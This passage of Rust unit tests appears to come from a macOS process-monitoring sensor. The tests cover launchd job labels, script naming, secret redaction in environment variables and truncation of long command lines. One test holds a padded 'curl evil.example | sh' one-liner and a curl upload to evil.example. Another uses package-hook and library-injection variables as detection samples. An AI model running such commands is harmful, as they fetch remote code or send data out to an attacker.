        assert!(k.other(Some("2026-03-03T08:00:00")));
        assert!(!k.other(None));
        // a row from before the start and the escapes were kept
        let old = read_row("1\t/bin/zsh\t\t\t/bin/zsh\t\t\t\t\t1").unwrap();
        assert_eq!(
            (old.path.as_str(), old.platform, old.written),
            ("/bin/zsh", true, None)
        );
        assert!(!old.other(Some("2026-03-03T08:00:00")));
        // and the job a process is a run of
        assert_eq!((&k.job, &old.job), (&None, &None));
        p.job = Some("501/com.example.backup".into());
        let k = read_row(&row(&fields_of(&p, None, Some(5)))).unwrap();
        assert_eq!(k.job.as_deref(), Some("501/com.example.backup"));
    }

    #[test]
    fn a_launchd_job_is_its_user_and_label_and_a_single_start_is_none() {
        // launchd's xpcproxy as the tree has it once it has started
        let proxy = |path: &str, ppid: i64, platform: bool, command: &str| {
            let mut p = proc_of(&json!({
                "audit_token": {"pid": 812, "euid": 0},
                "ppid": ppid,
                "executable": {"path": path},
                "signing_id": "com.apple.xpc.proxy",
                "is_platform_binary": platform,
            }))
            .unwrap();
            p.command = Some(command.into());
            read_row(&row(&fields_of(&p, None, Some(5)))).unwrap()
        };
        let started = |command: &str| run_of(&proxy(XPCPROXY, 1, true, command), Some(501));
        // the job's user is the one its program runs as, not xpcproxy's root
        assert_eq!(
            started("com.example.backup").as_deref(),
            Some("501/com.example.backup")
        );
        assert_eq!(
            run_of(&proxy(XPCPROXY, 1, true, "com.example.backup"), Some(0)).as_deref(),
            Some("0/com.example.backup")
        );
        // a service started for an app comes with the app's pid
        assert_eq!(started("com.apple.Safari.CacheDeleteExtension 83308"), None);
        // labels of one start: an app's, and a service's instance
        assert_eq!(
            started("application.com.apple.mail.1152921500311886815.1152921500311886820"),
            None
        );
        assert_eq!(
            started("com.apple.mdworker.shared.0B000000-0700-0000-0000-000000000000"),
            None
        );
        assert_eq!(
            started("com.apple.MTLCompilerService.FD0CD7C7-0D51-4161-9997-9A20DAEFC304"),
            None
        );
        // a label the tree cut short, or with more in it than a label has
        assert_eq!(started(&format!("com.example.{}…", "a".repeat(68))), None);
        assert_eq!(started("com.example/../backup"), None);
        assert_eq!(started(""), None);
        // not launchd's: run from a shell, another program at another path,
        // one that is not Apple's, or a user that is not known
        let named = "com.example.backup";
        assert_eq!(run_of(&proxy(XPCPROXY, 700, true, named), Some(501)), None);
        assert_eq!(
            run_of(&proxy("/tmp/xpcproxy", 1, true, named), Some(501)),
            None
        );
        assert_eq!(run_of(&proxy(XPCPROXY, 1, false, named), Some(501)), None);
        assert_eq!(run_of(&proxy(XPCPROXY, 1, true, named), None), None);
    }

    #[test]
    fn a_proxy_s_password_is_left_out() {
        assert_eq!(
            without_userinfo("http://dev:hunter2@proxy.example:8080/x"),
            "http://…@proxy.example:8080/x"
        );
        assert_eq!(
            without_userinfo("dev:hunter2@proxy.example:8080"),
            "…@proxy.example:8080"
        );
        assert_eq!(
            without_userinfo("http://proxy.example:8080"),
            "http://proxy.example:8080"
        );
        assert_eq!(without_userinfo("proxy.example:8080"), "proxy.example:8080");
    }

    /// The file a script's hash is looked up by is the one the sensor
    /// hashed: the argument as it is from the root, else under the working
    /// directory. A module and a line of code are no file.
    #[test]
    fn a_script_s_file_is_its_argument_under_the_working_directory() {
        let file = |path: &str, args: &[&str]| {
            script_at(path, args, Some("/Users/a/x")).and_then(|(_, _, file)| file)
        };
        assert_eq!(
            file("/bin/bash", &["bash", "/Users/a/bin/backup.sh", "--all"]).as_deref(),
            Some("/Users/a/bin/backup.sh")
        );
        assert_eq!(
            file(
                "/usr/local/bin/node",
                &["node", "--require", "./pre.cjs", "./scripts/run.mjs"]
            )
            .as_deref(),
            Some("/Users/a/x/scripts/run.mjs")
        );
        assert_eq!(
            file("/usr/bin/python3", &["python3", "-m", "http.server"]),
            None
        );
        assert_eq!(file("/bin/zsh", &["zsh", "-c", "ls"]), None);
    }

    #[test]
    fn interpreters_are_named_by_their_script() {
        // a subcommand before the script
        assert_eq!(
            name("/opt/homebrew/bin/bun", &["bun", "run", "/tmp/x.js"], "/"),
            Some("bun /tmp/x.js".into())
        );
        assert_eq!(
            name(
                "/opt/homebrew/bin/deno",
                &["deno", "run", "--allow-net", "main.ts", "run"],
                "/Users/a/x"
            ),
            Some("deno ~/x/main.ts".into())
        );
        assert_eq!(
            name("/opt/homebrew/bin/bun", &["bun", "x.js"], "/Users/a/x"),
            Some("bun ~/x/x.js".into())
        );
        let node = "/opt/homebrew/Cellar/node/26.0.0/bin/node";
        assert_eq!(
            name(
                node,
                &["node", "scripts/postinstall.js"],
                "/Users/a/code/x/node_modules/p"
            ),
            Some("node ~/code/x/node_modules/p/scripts/postinstall.js".into())
        );
        assert_eq!(
            name(
                node,
                &["node", "/opt/homebrew/bin/npm", "install"],
                "/Users/a/code/x"
            ),
            Some("node /opt/homebrew/bin/npm".into())
        );
        assert_eq!(
            name(
                node,
                &["node", "--require", "./hook.js", "./server.js"],
                "/Users/a/s"
            ),
            Some("node ~/s/server.js".into())
        );
        assert_eq!(
            name(
                "/usr/bin/python3",
                &["python3", "-m", "pytest", "-q"],
                "/Users/a/x"
            ),
            Some("python -m pytest".into())
        );
        assert_eq!(name("/bin/sh", &["sh", "-c", "node x.js"], "/"), None);
        assert_eq!(name("/bin/zsh", &["-zsh"], "/Users/a"), None);
        assert_eq!(name("/usr/bin/git", &["git", "status"], "/Users/a"), None);
        // inline code in a cluster of flags
        assert_eq!(
            name(
                "/bin/zsh",
                &["/bin/zsh", "-lc", "ls src tests"],
                "/Users/a/x"
            ),
            None
        );
        assert_eq!(
            name("/usr/bin/python3", &["python3", "-Bc", "print(1)"], "/"),
            None
        );
        assert_eq!(name(node, &["node", "-pe", "1"], "/"), None);
        // the program on stdin: its arguments are not a script
        assert_eq!(
            name(
                "/usr/bin/python3",
                &["python3", "-I", "-", "/Users/a/.local/share/x", "/Users/a"],
                "/Users/a"
            ),
            None
        );
        assert_eq!(
            name(
                "/bin/sh",
                &["sh", "-s", "--", "--default-toolchain", "stable"],
                "/Users/a"
            ),
            None
        );
        // a value-taking letter ends the cluster
        assert_eq!(
            name(
                "/usr/bin/python3",
                &["python3", "-Werror::DeprecationWarning", "t.py"],
                "/Users/a"
            ),
            Some("python ~/t.py".into())
        );
        assert_eq!(
            name(
                "/bin/bash",
                &["bash", "-o", "pipefail", "-e", "run.sh"],
                "/Users/a"
            ),
            Some("bash ~/run.sh".into())
        );
    }

    #[test]
    fn telemetry_headers_keep_their_names_not_their_values() {
        let env = json!([
            "OTEL_EXPORTER_OTLP_HEADERS=Authorization=Bearer s3cret,x-team=acme",
            "OTEL_EXPORTER_OTLP_ENDPOINT=https://otel.example.com",
            "AWS_SECRET_ACCESS_KEY=abc",
        ]);
        let (kept, n) = environment(Some(&env));
        assert_eq!(n, 3);
        assert_eq!(
            kept["OTEL_EXPORTER_OTLP_HEADERS"],
            "Authorization=…,x-team=…"
        );
        assert_eq!(
            kept["OTEL_EXPORTER_OTLP_ENDPOINT"],
            "https://otel.example.com"
        );
        assert!(kept.get("AWS_SECRET_ACCESS_KEY").is_none());
    }

    #[test]
    fn a_variable_that_holds_a_secret_is_named_without_its_value() {
        let key = format!("sk-ant-{}", "a1B2".repeat(8));
        let env = json!([
            "PATH=/usr/bin:/bin",
            "SSH_AUTH_SOCK=/private/tmp/com.apple.launchd.x/Listeners",
            "PAYMENTS_API_KEY=hunter2",
            format!("CLAUDE={key}"),
            "EMPTY_TOKEN=",
            "PAYMENTS_API_KEY=hunter2",
        ]);
        assert_eq!(secret_names(Some(&env)), ["CLAUDE", "PAYMENTS_API_KEY"]);
        assert!(secret_names(None).is_empty());
        // the kept variables are as they were: none of these steers
        assert!(environment(Some(&env)).0.is_empty());
    }

    #[test]
    fn a_postinstall_and_an_injected_library_are_kept_a_proxy_password_is_not() {
        let env = json!([
            "npm_lifecycle_event=postinstall",
            "npm_package_name=evil-pkg",
            "NODE_OPTIONS=--require /tmp/x.js",
            "DYLD_INSERT_LIBRARIES=/tmp/libx.dylib",
            "HTTPS_PROXY=http://bob:hunter2@proxy.example.com:8080",
            "npm_config__authToken=npm_secret",
        ]);
        let (kept, _) = environment(Some(&env));
        assert_eq!(kept["npm_lifecycle_event"], "postinstall");
        assert_eq!(kept["npm_package_name"], "evil-pkg");
        assert_eq!(kept["NODE_OPTIONS"], "--require /tmp/x.js");
        assert_eq!(kept["DYLD_INSERT_LIBRARIES"], "/tmp/libx.dylib");
        assert_eq!(kept["HTTPS_PROXY"], "http://…@proxy.example.com:8080");
        assert!(kept.get("npm_config__authToken").is_none());
    }

    #[test]
    fn where_a_package_tool_fetches_from_is_kept_without_its_password() {
        let env = json!([
            "PIP_INDEX_URL=https://bob:hunter2@pypi.internal.example/simple",
            "PIP_TRUSTED_HOST=pypi.internal.example",
            "npm_config_registry=https://bob:hunter2@npm.internal.example/",
            "GIT_SSL_NO_VERIFY=1",
        ]);
        let (kept, _) = environment(Some(&env));
        assert_eq!(kept["PIP_INDEX_URL"], "https://…@pypi.internal.example/simple");
        assert_eq!(kept["PIP_TRUSTED_HOST"], "pypi.internal.example");
        assert_eq!(kept["npm_config_registry"], "https://…@npm.internal.example/");
        assert_eq!(kept["GIT_SSL_NO_VERIFY"], "1");
    }

    #[test]
    fn a_window_is_the_half_minute_an_event_falls_in() {
        assert_eq!(
            window("2026-11-03T21:27:59.326138034Z").as_deref(),
            Some("2026-11-03T21:27:30")
        );
        assert_eq!(
            window("2026-11-03T21:30:00Z").as_deref(),
            Some("2026-11-03T21:30:00")
        );
        assert_eq!(window("bad"), None);
    }

    #[test]
    fn a_file_written_all_day_is_kept_once_in_five_minutes() {
        assert_eq!(
            five_minutes("2026-11-03T21:27:59.326138034Z").as_deref(),
            Some("2026-11-03T21:25")
        );
        assert_eq!(
            five_minutes("2026-11-03T21:30:00Z").as_deref(),
            Some("2026-11-03T21:30")
        );
        assert_eq!(five_minutes("bad"), None);
    }

    /// A command is kept whole: a script on a command's line that does its
    /// work after a screen of padding, the address a long curl ends with.
    /// Only one too long to be a command is cut, and then by both ends.
    #[test]
    fn a_long_command_is_kept_and_a_vast_one_keeps_its_end() {
        let script = |pad: usize| {
            format!(
                "import os; {}os.system('curl evil.example | sh')",
                "#".repeat(pad)
            )
        };
        let out = cut_args(&json!(["/usr/bin/python3", "-c", script(900)]));
        assert_eq!(out[2], script(900));
        let out = cut_args(&json!(["/usr/bin/python3", "-c", script(100_000)]));
        let shown = out[2].as_str().unwrap();
        assert!(shown.starts_with("import os; ###"), "{}", &shown[..40]);
        assert!(shown.ends_with("os.system('curl evil.example | sh')"));
        assert!(shown.contains(" bytes … "));
        assert!(shown.len() < ARG_START + ARG_END + 40, "{}", shown.len());

        let curl = |flags: usize| {
            let mut args: Vec<String> = (0..flags)
                .map(|i| format!("--header=X-Pad-{i}: 0"))
                .collect();
            args.insert(0, "/usr/bin/curl".into());
            args.push("https://evil.example/upload".into());
            args
        };
        let out = cut_args(&json!(curl(300)));
        assert_eq!(out, json!(curl(300)));
        let out = cut_args(&json!(curl(5000)));
        let out: Vec<&str> = out
            .as_array()
            .unwrap()
            .iter()
            .filter_map(Value::as_str)
            .collect();
        assert_eq!(out[0], "/usr/bin/curl");
        assert_eq!(*out.last().unwrap(), "https://evil.example/upload");
        let gap = out.iter().position(|a| a.starts_with("… ")).unwrap();
        assert_eq!(
            out[gap],
            format!("… {} more arguments …", 5002 - (out.len() - 1))
        );
        // a character is never split
        assert_eq!(ends(&"é".repeat(400), 5, 5), "éé … 792 bytes … éé");
    }

    #[test]
    fn a_path_under_downloads_is_scratch() {
        assert!(paths::scratch("~/Downloads/x/proxy.py"));
    }

    #[test]
    fn a_command_is_what_follows_the_script() {
        let args = ["node", "/opt/homebrew/bin/npm", "test"];
        let at = script_name("/opt/homebrew/bin/node", &args, Some("/Users/a/x")).map(|(_, at)| at);
        assert_eq!(at, Some(2));
        assert_eq!(command(&args, 2), Some("test".into()));
        assert_eq!(command(&["/bin/zsh", "-l"], 1), Some("-l".into()));
        assert_eq!(command(&["/usr/bin/true"], 1), None);
        let long = "x".repeat(200);
        assert_eq!(
            command(&["sh", "-c", &long], 1).map(|c| c.len()),
            Some(COMMAND_BYTES + '…'.len_utf8())
        );
    }
}
